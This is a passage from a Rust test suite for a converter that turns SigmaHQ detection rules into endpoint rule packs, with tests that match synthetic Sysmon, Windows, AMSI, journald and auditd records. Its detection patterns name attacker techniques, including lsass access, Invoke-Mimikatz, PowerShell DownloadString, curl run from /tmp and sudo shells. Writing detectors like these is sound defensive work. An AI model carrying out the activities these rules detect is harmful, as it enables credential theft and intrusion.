    );
    assert_eq!(scan.field("content_bytes"), vec![bytes(b"\x00\x01binary")]);
    assert_eq!(scan.field("session"), texts(&["18446744073709551615"]));
    assert_eq!(scan.field("process_id"), vec![FieldValue::Int(5150)]);
    assert_eq!(scan.field("original_size"), vec![FieldValue::Int(26)]);
    assert_eq!(scan.field("truncated"), texts(&["false"]));
    let mut sparse = amsi();
    sparse.content_name = None;
    sparse.content_bytes = None;
    sparse.suppressed_count = None;
    for name in ["content_name", "content_bytes", "suppressed_count"] {
        assert!(sparse.field(name).is_empty(), "{name}");
    }
}

fn release(files: &[(String, String)]) -> Vec<u8> {
    let mut zip = ZipWriter::new(Cursor::new(Vec::new()));
    for (path, text) in files {
        zip.start_file(path.as_str(), FullFileOptions::default())
            .unwrap();
        zip.write_all(text.as_bytes()).unwrap();
    }
    zip.start_file("version.txt", FullFileOptions::default())
        .unwrap();
    zip.write_all(VERSION_TEXT.as_bytes()).unwrap();
    zip.finish().unwrap().into_inner()
}

/// Converts SigmaHQ rules given as (id, logsource, detection body).
fn convert(rules: &[(&str, &str, &str)]) -> Conversion {
    let files: Vec<_> = rules
        .iter()
        .map(|(id, logsource, detection)| {
            (
                format!("rules/{id}.yml"),
                format!(
                    "id: {id}\ntitle: synthetic {id}\nlogsource: {logsource}\ndetection:\n{detection}"
                ),
            )
        })
        .collect();
    convert_sigma_hq(&release(&files), None, &Blocklist::default()).unwrap()
}

/// Returns the kinds of the rules converted from source rule `id`.
fn kinds_of(conversion: &Conversion, id: &str) -> Vec<RawEventKind> {
    conversion
        .rules
        .iter()
        .filter(|rule| rule.source_rule_id() == id)
        .map(rulec::Rule::kind)
        .collect()
}

#[test]
fn service_sysmon_rules_go_to_the_kind_of_each_event_id() {
    let c = convert(&[
        (
            "svc_4",
            "{product: windows, service: sysmon}",
            "  selection: {EventID: 4}\n  condition: selection\n",
        ),
        (
            "svc_16",
            "{product: windows, service: sysmon}",
            "  selection: {EventID: 16}\n  condition: selection\n",
        ),
        (
            "svc_25",
            "{product: windows, service: sysmon}",
            "  selection: {EventID: 25}\n  condition: selection\n",
        ),
        (
            "svc_255",
            "{product: windows, service: sysmon}",
            "  selection: {EventID: 255}\n  condition: selection\n",
        ),
        (
            "svc_multi",
            "{product: windows, service: sysmon}",
            "  selection: {EventID: [4, 16]}\n  condition: selection\n",
        ),
        (
            "svc_mixed",
            "{product: windows, service: sysmon}",
            "  selection: {EventID: [16, 27]}\n  condition: selection\n",
        ),
        (
            "svc_27",
            "{product: windows, service: sysmon}",
            "  selection: {EventID: 27}\n  condition: selection\n",
        ),
        (
            "svc_none",
            "{product: windows, service: sysmon}",
            "  selection: {Image|endswith: '\\cmd.exe'}\n  condition: selection\n",
        ),
    ]);
    assert_eq!(
        kinds_of(&c, "svc_4"),
        [RawEventKind::SysmonServiceStateChange]
    );
    assert_eq!(kinds_of(&c, "svc_16"), [RawEventKind::SysmonConfigChange]);
    assert_eq!(kinds_of(&c, "svc_25"), [RawEventKind::ProcessTamper]);
    assert_eq!(kinds_of(&c, "svc_255"), [RawEventKind::SysmonError]);
    let multi: BTreeSet<_> = kinds_of(&c, "svc_multi")
        .into_iter()
        .map(u32::from)
        .collect();
    assert_eq!(
        multi,
        BTreeSet::from([
            u32::from(RawEventKind::SysmonServiceStateChange),
            u32::from(RawEventKind::SysmonConfigChange)
        ])
    );
    assert_eq!(
        kinds_of(&c, "svc_mixed"),
        [RawEventKind::SysmonConfigChange]
    );
    for rule in &c.rules {
        assert_eq!(rule.os(), Some(rulec::Os::Windows));
    }
    assert_eq!(c.rules.len(), 7);
    let mut dropped = c
        .summary
        .dropped
        .get(reason::NO_INPUT_KIND)
        .unwrap()
        .clone();
    dropped.sort_unstable();
    assert_eq!(dropped, ["svc_27.yml", "svc_none.yml"]);
    assert!(c.summary.partially_dropped.is_empty());
}

#[test]
fn service_sysmon_event_id_comparisons_select_every_matching_kind() {
    let c = convert(&[
        (
            "svc_gte",
            "{product: windows, service: sysmon}",
            "  selection: {EventID|gte: 23}\n  condition: selection\n",
        ),
        (
            "svc_lt_list",
            "{product: windows, service: sysmon}",
            "  selection: {EventID|lt: [2, 5]}\n  condition: selection\n",
        ),
        (
            "svc_list",
            "{product: windows, service: sysmon}",
            "  selection: {EventID: [1, 22, 27]}\n  condition: selection\n",
        ),
        (
            "svc_contains",
            "{product: windows, service: sysmon}",
            "  selection: {EventID|contains: '1'}\n  condition: selection\n",
        ),
        (
            "svc_gte_all",
            "{product: windows, service: sysmon}",
            "  selection: {EventID: 16}\n  other: {EventID|gte|all: [1, 2]}\n  condition: selection\n",
        ),
        (
            "svc_gt_255",
            "{product: windows, service: sysmon}",
            "  selection: {EventID|gt: 255}\n  condition: selection\n",
        ),
        (
            "svc_between",
            "{product: windows, service: sysmon}",
            "  selection: {EventID|gt: 17, EventID|lt: 22}\n  condition: selection\n",
        ),
    ]);
    let kinds = |id: &str| -> Vec<u32> {
        let mut kinds: Vec<_> = kinds_of(&c, id).into_iter().map(u32::from).collect();
        kinds.sort_unstable();
        kinds
    };
    let expected = |list: &[RawEventKind]| -> Vec<u32> {
        let mut kinds: Vec<_> = list.iter().copied().map(u32::from).collect();
        kinds.sort_unstable();
        kinds
    };
    // `gte` reaches every known ID from 23 up, not only 23.
    assert_eq!(
        kinds("svc_gte"),
        expected(&[
            RawEventKind::FileDelete,
            RawEventKind::ProcessTamper,
            RawEventKind::FileDeleteDetected,
            RawEventKind::SysmonError,
        ])
    );
    // A list of comparison values selects what any of them does.
    assert_eq!(
        kinds("svc_lt_list"),
        expected(&[
            RawEventKind::ProcessCreate,
            RawEventKind::FileCreateTime,
            RawEventKind::NetworkConnect,
            RawEventKind::SysmonServiceStateChange,
        ])
    );
    assert_eq!(
        kinds("svc_list"),
        expected(&[RawEventKind::ProcessCreate, RawEventKind::DnsQuery])
    );
    assert_eq!(c.rules.len(), 4 + 4 + 2);
    // The converted rules keep the comparison: the kind's own records match.
    let gte: Vec<_> = c
        .rules
        .iter()
        .filter(|rule| rule.source_rule_id() == "svc_gte")
        .cloned()
        .collect();
    let compiled = compile(gte).unwrap();
    let mut matcher = compiled.matcher();
    assert_eq!(matcher.matches(&file_delete(), &[]).unwrap().len(), 1);
    assert_eq!(
        matcher
            .matches(&sysmon_error(ACCESS_DENIED), &[])
            .unwrap()
            .len(),
        1
    );
    assert!(matcher.matches(&dns_event(), &[]).unwrap().is_empty());
    for (why, ids) in [
        (
            "unsupported_event_id_modifier:contains",
            &["svc_contains.yml"][..],
        ),
        (
            "unsupported_event_id_modifier:all",
            &["svc_gte_all.yml"][..],
        ),
        (
            reason::NO_INPUT_KIND,
            &["svc_between.yml", "svc_gt_255.yml"][..],
        ),
    ] {
        let mut dropped = c.summary.dropped.get(why).unwrap().clone();
        dropped.sort_unstable();
        assert_eq!(dropped, ids, "{why}");
    }
    assert_eq!(c.summary.dropped.len(), 3);
    assert!(c.summary.partially_dropped.is_empty());
}

/// The SigmaHQ rules matched against the samples: (id, logsource,
/// detection body).
const RULES: &[(&str, &str, &str)] = &[
    // The SigmaHQ Sysmon configuration rules, in their source shapes.
    (
        "sysmon_config_modification",
        "{product: windows, service: sysmon}",
        "  selection:\n    EventID: 16\n  condition: selection\n",
    ),
    (
        "sysmon_config_modification_status",
        "{product: windows, category: sysmon_status}",
        "  selection_stop:\n    State: Stopped\n  selection_conf:\n    - 'Sysmon config state changed'\n  filter_main_generic:\n    State: Started\n  condition: 1 of selection_* and not 1 of filter_main_*\n",
    ),
    (
        "sysmon_config_modification_error",
        "{product: windows, category: sysmon_error}",
        "  selection_error:\n    Description|contains:\n      - 'Failed to open service configuration with error'\n      - 'Failed to connect to the driver to update configuration'\n  filter_main_generic_english:\n    Description|contains|all:\n      - 'Failed to open service configuration with error'\n      - 'Last error: The media is write protected.'\n  filter_main_by_errorcode:\n    Description|contains:\n      - 'Failed to open service configuration with error 19'\n      - 'Failed to open service configuration with error 93'\n  condition: selection_error and not 1 of filter_main_*\n",
    ),
    (
        "svc_tamper",
        "{product: windows, service: sysmon}",
        "  selection: {EventID: 25, Type: 'Image is replaced'}\n  condition: selection\n",
    ),
    // One rule per Sysmon category.
    (
        "proc_creation",
        "{product: windows, category: process_creation}",
        "  selection: {Image|endswith: '\\cmd.exe', CommandLine|contains: 'whoami', Hashes|contains: 'IMPHASH='}\n  condition: selection\n",
    ),
    (
        "proc_creation_event_id",
        "{product: windows, category: process_creation}",
        "  selection: {EventID: 1, IntegrityLevel: High}\n  condition: selection\n",
    ),
    (
        "proc_creation_lnx",
        "{product: linux, category: process_creation}",
        "  selection: {CommandLine|contains: 'whoami'}\n  condition: selection\n",
    ),
    (
        "file_change",
        "{product: windows, category: file_change}",
        "  selection: {TargetFilename|endswith: '.exe'}\n  condition: selection\n",
    ),
    (
        "net_connection_lnx",
        "{product: linux, category: network_connection}",
        "  selection: {Image|endswith: '/curl', DestinationIp|cidr: '203.0.113.0/24', DestinationPort: 443, Initiated: 'true'}\n  condition: selection\n",
    ),
    (
        "proc_termination",
        "{product: windows, category: process_termination}",
        "  selection: {Image|endswith: '\\malware.exe'}\n  condition: selection\n",
    ),
    (
        "driver_load",
        "{product: windows, category: driver_load}",
        "  selection: {ImageLoaded|endswith: '.sys', Signed: 'false'}\n  condition: selection\n",
    ),
    (
        "image_load",
        "{product: windows, category: image_load}",
        "  selection: {Image|endswith: '\\rundll32.exe', ImageLoaded|endswith: '\\dbghelp.dll'}\n  condition: selection\n",
    ),
    (
        "create_remote_thread",
        "{product: windows, category: create_remote_thread}",
        "  selection: {SourceImage|endswith: '\\powershell.exe', TargetImage|endswith: '\\lsass.exe'}\n  condition: selection\n",
    ),
    (
        "raw_access_thread",
        "{product: windows, category: raw_access_thread}",
        "  selection: {Device|contains: '\\Device\\HarddiskVolume'}\n  condition: selection\n",
    ),
    (
        "process_access",
        "{product: windows, category: process_access}",
        "  selection: {TargetImage|endswith: '\\lsass.exe', CallTrace|contains: 'dbghelp.dll'}\n  condition: selection\n",
    ),
    (
        "file_event",
        "{product: windows, category: file_event}",
        "  selection: {TargetFilename|endswith: '.ps1'}\n  condition: selection\n",
    ),
    (
        "registry_add",
        "{product: windows, category: registry_add}",
        "  selection: {TargetObject|endswith: '\\CurrentVersion\\Run'}\n  condition: selection\n",
    ),
    (
        "registry_set",
        "{product: windows, category: registry_set}",
        "  selection: {TargetObject|contains: '\\CurrentVersion\\Run\\', Details|contains: 'powershell'}\n  condition: selection\n",
    ),
    (
        "registry_rename",
        "{product: windows, category: registry_rename}",
        "  selection: {NewName|endswith: '\\evil'}\n  condition: selection\n",
    ),
    (
        "create_stream_hash",
        "{product: windows, category: create_stream_hash}",
        "  selection: {TargetFilename|endswith: ':Zone.Identifier', Contents|contains: 'ZoneId=3'}\n  condition: selection\n",
    ),
    (
        "pipe_created",
        "{product: windows, category: pipe_created}",
        "  selection: {PipeName|startswith: '\\PSHost'}\n  condition: selection\n",
    ),
    (
        "dns_query",
        "{product: windows, category: dns_query}",
        "  selection: {QueryName|endswith: '.example.test', QueryResults|contains: '203.0.113.'}\n  condition: selection\n",
    ),
    (
        "file_delete",
        "{product: windows, category: file_delete}",
        "  selection: {TargetFilename|endswith: '.evtx'}\n  condition: selection\n",
    ),
    (
        "process_tampering",
        "{product: windows, category: process_tampering}",
        "  selection: {Type: 'Image is replaced'}\n  condition: selection\n",
    ),
    (
        "file_delete_detected",
        "{product: windows, category: file_delete_detected}",
        "  selection: {TargetFilename|endswith: '.dmp', IsExecutable: 'false'}\n  condition: selection\n",
    ),
    // Windows event logs and AMSI.
    (
        "failed_logon",
        "{product: windows, service: security}",
        "  selection: {EventID: 4625, LogonType: 3, IpAddress|cidr: '203.0.113.0/24'}\n  condition: selection\n",
    ),
    (
        "ps_download",
        "{product: windows, category: ps_script}",
        "  selection: {ScriptBlockText|contains: '.DownloadString('}\n  condition: selection\n",
    ),
    (
        "ps_mimikatz",
        "{product: windows, category: ps_script}",
        "  selection: {ScriptBlockText|contains: 'Invoke-Mimikatz'}\n  condition: selection\n",
    ),
    (
        "defender_eicar",
        "{product: windows, service: windefend}",
        "  selection: {EventID: 1116, 'Threat Name|contains': 'EICAR'}\n  condition: selection\n",
    ),
    // journald and auditd.
    (
        "sshd_failure",
        "{product: linux, service: sshd}",
        "  keywords:\n    - 'Failed password for invalid user'\n  condition: keywords\n",
    ),
    (
        "sudo_shell",
        "{product: linux, service: sudo}",
        "  keywords:\n    - 'COMMAND=/bin/sh'\n  condition: keywords\n",
    ),
    (
        "auditd_curl",
        "{product: linux, service: auditd}",
        "  execve: {type: EXECVE, a0: curl}\n  loader: {type: PATH, name: '/lib64/ld-linux-x86-64.so.2'}\n  title: {proctitle|contains: '/tmp/x'}\n  condition: execve and loader and title\n",
    ),
];

#[test]
fn converted_sigma_hq_rules_match_host_records() {
    let c = convert(RULES);
    assert!(c.summary.dropped.is_empty(), "{:?}", c.summary.dropped);
    assert!(c.summary.partially_dropped.is_empty());
    for rule in &c.rules {
        assert!(rulec::unknown_fields(rule).unwrap().is_empty());
    }
    assert_eq!(
        kinds_of(&c, "sysmon_config_modification"),
        [RawEventKind::SysmonConfigChange]
    );
    assert_eq!(
        kinds_of(&c, "sysmon_config_modification_status"),
        [
            RawEventKind::SysmonServiceStateChange,
            RawEventKind::SysmonConfigChange
        ]
    );
    assert_eq!(
        kinds_of(&c, "sysmon_config_modification_error"),
        [RawEventKind::SysmonError]
    );
    let compiled = compile(c.rules).unwrap();
    assert!(compiled.stats().excluded().is_empty());
    let mut matcher = compiled.matcher();
    let mut matched = |event: &dyn Event| -> Vec<String> {
        let mut ids: Vec<_> = matcher
            .matches(event, &[])
            .unwrap()
            .iter()
            .map(|m| m.rule().source_rule_id().to_string())
            .collect();
        ids.sort_unstable();
        ids
    };
    let mut headless = process_create();
    headless.endpoint = None;
    let mut linux_process = process_create();
    linux_process.endpoint = Some(header(OsFamily::Linux));
    let mut windows_journald = journald_sshd("sshd");
    windows_journald.endpoint = header(OsFamily::Windows);
    let mut linux_amsi = amsi();
    linux_amsi.endpoint = header(OsFamily::Linux);
    let mut cmd_amsi = amsi();
    cmd_amsi.app_family = s("cmd");
    let mut registry_delete = registry_object_add_del();
    registry_delete.event_type = s("DeleteKey");
    let cases: Vec<(Box<dyn Event>, &[&str])> = vec![
        (
            Box::new(process_create()),
            &["proc_creation", "proc_creation_event_id"],
        ),
        (Box::new(linux_process), &["proc_creation_lnx"]),
        (Box::new(headless), &[]),
        (Box::new(file_creation_time_changed()), &["file_change"]),
        (Box::new(network_connection()), &["net_connection_lnx"]),
        (
            Box::new(sysmon_service_state_change("Stopped")),
            &["sysmon_config_modification_status"],
        ),
        (Box::new(sysmon_service_state_change("Started")), &[]),
        (Box::new(process_terminated()), &["proc_termination"]),
        (Box::new(driver_load()), &["driver_load"]),
        (Box::new(image_loaded()), &["image_load"]),
        (Box::new(create_remote_thread()), &["create_remote_thread"]),
        (Box::new(raw_access_read()), &["raw_access_thread"]),
        (Box::new(process_access()), &["process_access"]),
        (Box::new(file_create()), &["file_event"]),
        (Box::new(registry_object_add_del()), &["registry_add"]),
        (Box::new(registry_delete), &[]),
        (Box::new(registry_value_set()), &["registry_set"]),
        (Box::new(registry_key_value_rename()), &["registry_rename"]),
        (Box::new(file_create_stream_hash()), &["create_stream_hash"]),
        (
            Box::new(sysmon_config_change()),
            &[
                "sysmon_config_modification",
                "sysmon_config_modification_status",
            ],
        ),
        (Box::new(pipe_event()), &["pipe_created"]),
        (Box::new(dns_event()), &["dns_query"]),
        (Box::new(file_delete()), &["file_delete"]),
        (
            Box::new(process_tampering()),
            &["process_tampering", "svc_tamper"],
        ),
        (Box::new(file_delete_detected()), &["file_delete_detected"]),
        (
            Box::new(sysmon_error(ACCESS_DENIED)),
            &["sysmon_config_modification_error"],
        ),
        (
            Box::new(sysmon_error(
                "Failed to open service configuration with error 19 - Last error: x",
            )),
            &[],
        ),
        (Box::new(sysmon_error("Unrelated failure")), &[]),
        (Box::new(security_4625()), &["failed_logon"]),
        (Box::new(powershell_4104()), &["ps_download"]),
        (Box::new(classic_400()), &[]),
        (Box::new(defender_1116()), &["defender_eicar"]),
        (Box::new(journald_sshd("sshd")), &["sshd_failure"]),
        (Box::new(journald_sshd("sshd-session")), &["sshd_failure"]),
        (Box::new(journald_sshd("sshd-auth")), &[]),
        (Box::new(journald_sshd("sudo")), &[]),
        (Box::new(windows_journald), &[]),
        (Box::new(journald_bytes()), &["sudo_shell"]),
        (Box::new(auditd()), &["auditd_curl"]),
        (Box::new(amsi()), &["ps_mimikatz"]),
        (Box::new(linux_amsi), &[]),
        (Box::new(cmd_amsi), &[]),
    ];
    let mut covered = BTreeSet::new();
    for (event, expected) in &cases {
        let ids = matched(event.as_ref());
        assert_eq!(ids, *expected, "{:?}", event.kind());
        if !expected.is_empty() {
            covered.insert(u32::from(event.kind()));
        }
    }
    // Every host kind matched at least one converted rule.
    let all: BTreeSet<_> = host_samples()
        .iter()
        .map(|(_, kind)| u32::from(*kind))
        .collect();
    assert_eq!(covered, all);
}

#[cfg(feature = "endpoint")]
#[test]
fn endpoint_differential_on_every_host_kind() {
    use std::collections::BTreeMap;

    use senta_protocol::{
        rule_pack::EndpointRulePack,
        rules::Engine,
        telemetry::fields::{Data, FieldValue as EndpointValue},
    };
    struct View {
        kind: u16,
        os: senta_protocol::host::OsFamily,
        fields: BTreeMap<String, Vec<EndpointValue>>,
    }
    impl senta_protocol::telemetry::fields::Event for View {
        fn kind(&self) -> u16 {
            self.kind
        }
        fn os(&self) -> &senta_protocol::host::OsFamily {
            &self.os
        }
        fn values(&self, n: &str) -> &[EndpointValue] {
            self.fields.get(n).map_or(&[], Vec::as_slice)
        }
        fn field_names(&self) -> Vec<&str> {
            self.fields.keys().map(String::as_str).collect()
        }
    }
    let version = rulec::SourceVersion {
        version: "test".into(),
        release_name: None,
        order_key: rulec::OrderKey {
            date: "2026-12-18".parse().unwrap(),
            number: None,
        },
        content_digest: "test".into(),
    };
    let ids: BTreeMap<_, _> = sysmon_samples()
        .into_iter()
        .map(|(_, k, id)| (u32::from(k), u16::try_from(id).unwrap()))
        .collect();
    for (event, kind) in host_samples() {
        let os = if event.os_family() == Some(&OsFamily::Linux) {
            "linux"
        } else {
            "windows"
        };
        let columns = if kind == RawEventKind::Journald {
            &["fields.SYSLOG_IDENTIFIER"][..]
        } else {
            catalog_fields(kind).unwrap()
        };
        let field = columns.iter().find(|f| !event.field(f).is_empty()).unwrap();
        let fields = columns
            .iter()
            .map(|f| {
                (
                    f.to_string(),
                    event
                        .field(f)
                        .iter()
                        .map(|v| {
                            let b = v.as_bytes().into_owned();
                            EndpointValue {
                                original_len: b.len(),
                                data: Data::Bytes(b),
                            }
                        })
                        .collect(),
                )
            })
            .collect();
        let number = ids.get(&u32::from(kind)).copied().unwrap_or(match kind {
            RawEventKind::WindowsEventLog => 1000,
            RawEventKind::Amsi => 1001,
            RawEventKind::Journald => 1100,
            RawEventKind::Auditd => 1101,
            _ => 0,
        });
        let view = View {
            kind: number,
            os: if os == "linux" {
                senta_protocol::host::OsFamily::Linux
            } else {
                senta_protocol::host::OsFamily::Windows
            },
            fields,
        };
        let kind_name = match kind {
            RawEventKind::WindowsEventLog => "endpoint_windows_event_log".into(),
            RawEventKind::Amsi => "endpoint_amsi".into(),
            RawEventKind::Journald => "endpoint_journald".into(),
            RawEventKind::Auditd => "endpoint_auditd".into(),
            _ => {
                let mut name = String::new();
                for c in format!("{kind:?}").chars() {
                    if c.is_ascii_uppercase() && !name.is_empty() {
                        name.push('_');
                    }
                    name.push(c.to_ascii_lowercase());
                }
                name
            }
        };
        for exists in [true, false] {
            let rule=rulec::Rule::from_yaml(&format!("source: sigma_hq\nsource_rule_id: test\nmodel: SigmaSignature\ntitle: test\nseverity: high\nos: {os}\nlogsource:\n  category: {kind_name}\ndetection:\n  s:\n    {field}|exists: {exists}\n  condition: s\n")).unwrap();
            let (rs, s) = rulec::endpoint::convert(
                rulec::Source::SigmaHq,
                &version,
                std::slice::from_ref(&rule),
            )
            .unwrap();
            assert_eq!(rs.len(), 1, "{kind:?}: {s:?}");
            assert_eq!(rs[0].kind, number);
            let engine = Engine::compile(EndpointRulePack {
                format: 1,
                sources: vec![],
                rules: rs,
            })
            .unwrap();
            let compiled = compile([rule]).unwrap();
            let mut matcher = compiled.matcher();
            let hog = matcher.matches(event.as_ref(), &[]).unwrap();
            let endpoint = engine.evaluate(&view, None).unwrap();
            assert_eq!(hog.len(), usize::from(exists));
            assert_eq!(hog.len(), endpoint.len(), "{kind:?}");
            for h in hog {
                for f in h.fields() {
                    assert!(endpoint[0].matched_fields.iter().any(|ef| ef == f));
                }
            }
        }
    }
}

#[cfg(feature = "endpoint")]
#[test]
fn endpoint_converted_sigma_fields_on_host_records() {
    use std::collections::BTreeMap;

    use senta_protocol::{
        rule_pack::EndpointRulePack,
        rules::Engine,
        telemetry::fields::{Data, FieldValue as EndpointValue},
    };

    struct View {
        kind: u16,
        fields: BTreeMap<String, Vec<EndpointValue>>,
    }
    impl senta_protocol::telemetry::fields::Event for View {
        fn kind(&self) -> u16 {
            self.kind
        }
        fn os(&self) -> &senta_protocol::host::OsFamily {
            &senta_protocol::host::OsFamily::Windows
        }
        fn values(&self, field: &str) -> &[EndpointValue] {
            self.fields.get(field).map_or(&[], Vec::as_slice)
        }
        fn field_names(&self) -> Vec<&str> {
            self.fields.keys().map(String::as_str).collect()
        }
    }
    let mut wrong_image = process_create();
    wrong_image.image = s("C:\\Windows\\notepad.exe");
    let mut wrong_command = process_create();
    wrong_command.command_line = s("cmd.exe /c echo hello");
    let mut wrong_id = powershell_4104();
    wrong_id.event_id = Some(4103);
    type Case = (
        &'static str,
        &'static str,
        u16,
        Box<dyn Event>,
        Box<dyn Event>,
    );
    let mut cases: Vec<Case> = vec![
        (
            "{product: windows, category: process_creation}",
            "{Image|endswith: '\\cmd.exe'}",
            1,
            Box::new(process_create()),
            Box::new(wrong_image),
        ),
        (
            "{product: windows, category: process_creation}",
            "{CommandLine|contains: 'whoami'}",
            1,
            Box::new(process_create()),
            Box::new(wrong_command),
        ),
        (
            "{product: windows, service: powershell}",
            "{EventID: 4104}",
            1000,
            Box::new(powershell_4104()),
            Box::new(wrong_id),
        ),
    ];

    // Exercise modifier expansion and PCRE translation through the same Sigma
    // mapping and Giganto field adapter used by production host events.
    for (selection, yes, no) in [
        ("{Image|cased: 'evil.exe'}", "evil.exe", "EVIL.EXE"),
        ("{Image|re|i: 'evil'}", "EVIL", "good"),
        ("{Image|contains|all: ['ev', 'il']}", "evil", "ev"),
        ("{Image|base64|contains: 'evil'}", "ZXZpbA==", "evil"),
        ("{Image|base64offset|contains: 'evil'}", "ZXZpb", "evil"),
        ("{Image|utf16le|contains: 'ab'}", "a\0b\0", "ab"),
        ("{Image|utf16be|contains: 'ab'}", "\0a\0b", "ab"),
        ("{Image|wide|contains: 'ab'}", "a\0b\0", "ab"),
        // UTF-16's BOM is not UTF-8; Base64 makes the expanded bytes packable.
        ("{Image|utf16|base64|contains: 'ab'}", "//5hAGIA", "YWI="),
        ("{Image|windash: '-x'}", "/x", "+x"),
        ("{Image|len: 4}", "evil", "evils"),
        ("{Image|len|gt: 3}", "evil", "ev"),
        ("{Image|len|gte: 4}", "evil", "ev"),
        ("{Image|len|lt: 4}", "ev", "evil"),
        ("{Image|len|lte: 3}", "ev", "evil"),
        ("{Image|fieldref: ParentImage}", "evil", "good"),
        ("{Image|neq: 'good'}", "evil", "good"),
        (r"{Image: !bytes 'a\x00b'}", "a\0b", "ab"),
        ("{Image: 42}", "+00042", "42x"),
        ("{Image|gt: 3}", "4", "bad"),
        ("{Image|gte: 3}", "3", "2"),
        ("{Image|lt: 3}", "2", "3"),
        ("{Image|lte: 3}", "3", "4"),
        ("{Image: 'a*b'}", "a\nb", "ac"),
        ("{Image|re: 'foo$'}", "abcfoo\n", "foo\nx"),
        (r"{Image|re: 'foo\Z'}", "abcfoo\n", "foo\nx"),
        (r"{Image|re: 'foo\z'}", "abcfoo", "foo\n"),
        (r"{Image|re: '\Q[x].\E'}", "[x].", "x"),
        (r"{Image|re: '\014'}", "\x0c", "b"),
        (r"{Image|re: '\141'}", "a", "b"),
        (r"{Image|re: '\o{141}'}", "a", "b"),
        ("{Image|re|m: '^foo$'}", "x\nfoo\nx", "xfoo"),
        ("{Image|re|s: 'a.b'}", "a\nb", "ab"),
        ("{Image|re: 'a.b'}", "acb", "a\nb"),
        (r"{Image|re: '\bevil\b'}", " evil ", "devil"),
        (r"{Image|re: '\Bevil\B'}", "devils", "evil"),
        (r"{Image|re: '[a-c]\d\s\w.'}", "b2 x!", "d2 x!"),
    ] {
        let record = |image: &str| {
            let mut event = process_create();
            event.image = s(image);
            event.parent_image = s("evil");
            Box::new(event) as Box<dyn Event>
        };
        cases.push((
            "{product: windows, category: process_creation}",
            selection,
            1,
            record(yes),
            record(no),
        ));
    }
    let mut missing_id = powershell_4104();
    missing_id.event_id = None;
    cases.push((
        "{product: windows, service: powershell}",
        "{EventID: null}",
        1000,
        Box::new(missing_id.clone()),
        Box::new(powershell_4104()),
    ));
    cases.push((
        "{product: windows, service: powershell}",
        "{EventID|exists: true}",
        1000,
        Box::new(powershell_4104()),
        Box::new(missing_id),
    ));
    for (logsource, selection, kind, yes, no) in cases {
        let archive = release(&[(
            "rules/test.yml".into(),
            format!(
                "id: test\ntitle: test\nlevel: high\nlogsource: {logsource}\ndetection:\n  selection: {selection}\n  condition: selection\n"
            ),
        )]);
        let conversion = convert_sigma_hq(&archive, None, &Blocklist::default()).unwrap();
        assert_eq!(conversion.rules.len(), 1, "{selection}");
        let (rules, summary) = rulec::endpoint::convert(
            rulec::Source::SigmaHq,
            &conversion.summary.source_version,
            &conversion.rules,
        )
        .unwrap();
        assert_eq!(rules.len(), 1, "{summary:?}");
        let pack = EndpointRulePack {
            format: 1,
            sources: vec![],
            rules,
        };
        pack.validate().unwrap();
        let engine = Engine::compile(pack).unwrap();
        let compiled = compile(conversion.rules).unwrap();
        let mut matcher = compiled.matcher();
        for (event, expected) in [(yes, true), (no, false)] {
            let fields = catalog_fields(event.kind())
                .unwrap()
                .iter()
                .map(|field| {
                    (
                        field.to_string(),
                        event
                            .field(field)
                            .iter()
                            .map(|v| {
                                let bytes = v.as_bytes().into_owned();
                                EndpointValue {
                                    original_len: bytes.len(),
                                    data: Data::Bytes(bytes),
                                }
                            })
                            .collect(),
                    )
                })
                .collect();
            let endpoint = engine.evaluate(&View { kind, fields }, None).unwrap();
            let hog = matcher.matches(event.as_ref(), &[]).unwrap();
            assert_eq!(!hog.is_empty(), expected, "{selection}");
            assert_eq!(hog.len(), endpoint.len(), "{selection}");
            for hit in hog {
                let matched = endpoint.first().unwrap();
                assert!(
                    hit.fields()
                        .iter()
                        .all(|f| matched.matched_fields.iter().any(|ef| ef == f)),
                    "{selection}"
                );
            }
        }
    }
}

/// A senta-protocol view of a host record: the record's catalog fields as
/// the bytes the Hog matcher reads, and the OS family of its header.
#[cfg(feature = "endpoint")]
struct EndpointView {
    kind: u16,
    os: senta_protocol::host::OsFamily,
    fields: std::collections::BTreeMap<String, Vec<senta_protocol::telemetry::fields::FieldValue>>,
}

#[cfg(feature = "endpoint")]
impl EndpointView {
    fn new(event: &dyn Event, kind: u16) -> Self {
        use senta_protocol::telemetry::fields::{Data, FieldValue as EndpointValue};

        let os = match event.os_family() {
            Some(OsFamily::Linux) => senta_protocol::host::OsFamily::Linux,
            Some(OsFamily::Windows) => senta_protocol::host::OsFamily::Windows,
            other => panic!("host record without a Windows or Linux header: {other:?}"),
        };
        let fields = catalog_fields(event.kind())
            .unwrap()
            .iter()
            .map(|field| {
                (
                    field.to_string(),
                    event
                        .field(field)
                        .iter()
                        .map(|v| {
                            let bytes = v.as_bytes().into_owned();
                            EndpointValue {
                                original_len: bytes.len(),
                                data: Data::Bytes(bytes),
                            }
                        })
                        .collect(),
                )
            })
            .collect();
        Self { kind, os, fields }
    }
}

#[cfg(feature = "endpoint")]
impl senta_protocol::telemetry::fields::Event for EndpointView {
    fn kind(&self) -> u16 {
        self.kind
    }
    fn os(&self) -> &senta_protocol::host::OsFamily {
        &self.os
    }
    fn values(&self, field: &str) -> &[senta_protocol::telemetry::fields::FieldValue] {
        self.fields.get(field).map_or(&[], Vec::as_slice)
    }
    fn field_names(&self) -> Vec<&str> {
        self.fields.keys().map(String::as_str).collect()
    }
}

/// Converts one SigmaHQ rule given as its logsource and detection body.
#[cfg(feature = "endpoint")]
fn endpoint_sigma_rule(logsource: &str, detection: &str) -> Conversion {
    let archive = release(&[(
        "rules/test.yml".into(),
        format!(
            "id: test\ntitle: test\nlevel: high\nlogsource: {logsource}\ndetection:\n{detection}"
        ),
    )]);
    let conversion = convert_sigma_hq(&archive, None, &Blocklist::default()).unwrap();
    assert_eq!(conversion.rules.len(), 1, "{detection}");
    conversion
}

/// Converts a SigmaHQ rule for the endpoint, requires it retained, and
/// evaluates every record with both the Hog matcher and the evaluator.
/// Returns the converted rule's predicates.
#[cfg(feature = "endpoint")]
fn endpoint_differential(
    logsource: &str,
    detection: &str,
    kind: u16,
    records: &[(&dyn Event, bool)],
) -> Vec<senta_protocol::rule_pack::Predicate> {
    use senta_protocol::{rule_pack::EndpointRulePack, rules::Engine};

    // A case proves nothing unless both outcomes occur on host records.
    assert!(records.iter().any(|(_, want)| *want), "{detection}");
    assert!(records.iter().any(|(_, want)| !*want), "{detection}");
    let conversion = endpoint_sigma_rule(logsource, detection);
    let (rules, summary) = rulec::endpoint::convert(
        rulec::Source::SigmaHq,
        &conversion.summary.source_version,
        &conversion.rules,
    )
    .unwrap();
